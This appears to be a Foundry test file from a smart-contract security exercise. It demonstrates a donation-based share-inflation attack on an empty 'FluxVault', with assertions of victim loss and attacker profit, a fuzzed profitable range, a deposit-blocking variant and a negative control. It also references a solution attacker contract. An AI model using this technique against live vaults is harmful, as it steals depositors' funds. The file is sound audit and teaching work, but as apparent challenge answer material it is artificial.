// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import {Test} from "lib/forge-std/src/Test.sol";
import {FluxVault} from "../src/FluxVault.sol";
import {DonationAttacker} from "solution/DonationAttacker.sol";

/// FV-02: donation-based share inflation (first-depositor / rounding attack)
contract FluxVaultDonationTest is Test {
    FluxVault vault; // starts EMPTY: the attack needs (almost) no other shareholders
    address attackerEOA = makeAddr("attacker");
    address victim = makeAddr("victim");
    address alice = makeAddr("alice");

    function setUp() public {
        vault = new FluxVault();
        vm.deal(attackerEOA, 100 ether);
        vm.deal(victim, 100 ether);
        vm.deal(alice, 200 ether);
    }

    function _prepare(FluxVault v, uint256 donation) internal returns (DonationAttacker atk) {
        vm.startPrank(attackerEOA);
        atk = new DonationAttacker(v);
        atk.prepare{value: donation + 1}();
        vm.stopPrank();
    }

    function test_FV02_DonationInflation_VictimLosesAttackerGains() public {
        uint256 attackerStart = attackerEOA.balance;

        // 1+2) attacker mints 1 share for 1 wei, then donates 10 ETH to the vault
        DonationAttacker atk = _prepare(vault, 10 ether);
        assertEq(vault.totalSupply(), 1);
        assertEq(address(vault).balance, 10 ether + 1);

        // 3) victim deposits 15 ETH: 15e18 * 1 / (10e18 + 1) = 1.4999.. rounds DOWN to 1 share
        vm.prank(victim);
        uint256 victimShares = vault.deposit{value: 15 ether}();
        assertEq(victimShares, 1, "15 ETH bought a single share");

        // 4) attacker redeems their share for half of the 25 ETH pool
        vm.prank(attackerEOA);
        atk.cashOut();

        // 5) victim redeems theirs
        vm.prank(victim);
        uint256 victimOut = vault.withdraw(1);

        uint256 attackerProfit = attackerEOA.balance - attackerStart;
        emit log_named_decimal_uint("victim deposited ", 15 ether, 18);
        emit log_named_decimal_uint("victim withdrew  ", victimOut, 18);
        emit log_named_decimal_uint("attacker profit  ", attackerProfit, 18);

        assertEq(victimOut, 12.5 ether + 1, "victim lost ~2.5 ETH");
        assertEq(attackerProfit, 2.5 ether - 1, "attacker gained ~2.5 ETH");
        assertEq(vault.totalSupply(), 0);
    }

    /// Works when  donation + 1 <= deposit < 2 * (donation + 1).
    /// Profit = (deposit - donation - 1) / 2: best when the donation is just over half the deposit.
    function test_FV02_BestCase_DonationJustOverHalfTheDeposit() public {
        uint256 start = attackerEOA.balance;
        DonationAttacker atk = _prepare(vault, 7.5 ether);

        vm.prank(victim);
        assertEq(vault.deposit{value: 15 ether}(), 1);

        vm.prank(attackerEOA);
        atk.cashOut();
        assertGt(attackerEOA.balance - start, 3.7 ether, "attacker nets ~3.75 ETH (25% of the deposit)");
    }

    function testFuzz_FV02_ProfitableForAnyDonationBetweenHalfAndFullDeposit(uint256 donation) public {
        donation = bound(donation, 7.5 ether, 13 ether);
        uint256 start = attackerEOA.balance;
        DonationAttacker atk = _prepare(vault, donation);

        vm.prank(victim);
        vault.deposit{value: 15 ether}();
        vm.prank(attackerEOA);
        atk.cashOut();

        assertGt(attackerEOA.balance, start, "attacker is up");
    }

    /// If the donation is bigger than the deposit, the victim's shares round to ZERO.
    /// The deposit reverts instead of stealing, but every deposit below the donation is now blocked.
    function test_FV02_TooLargeDonation_BlocksSmallDepositsInstead() public {
        _prepare(vault, 20 ether);
        vm.prank(victim);
        vm.expectRevert(bytes("Zero shares"));
        vault.deposit{value: 15 ether}();
    }

    /// Negative control: with other shareholders already in the pool, the same trick FAILS.
    /// The donation is mostly shared with them, and rounding is negligible on a large share base.
    function test_FV02_Precondition_PopulatedVaultIsNotExploitable() public {
        vm.prank(alice);
        vault.deposit{value: 100 ether}();

        uint256 start = attackerEOA.balance;
        DonationAttacker atk = _prepare(vault, 10 ether);

        vm.prank(victim);
        uint256 victimShares = vault.deposit{value: 15 ether}();
        assertGt(victimShares, 13 ether, "victim gets a normal number of shares");

        vm.prank(attackerEOA);
        atk.cashOut();
        assertLt(attackerEOA.balance, start, "attacker LOSES money");
    }
}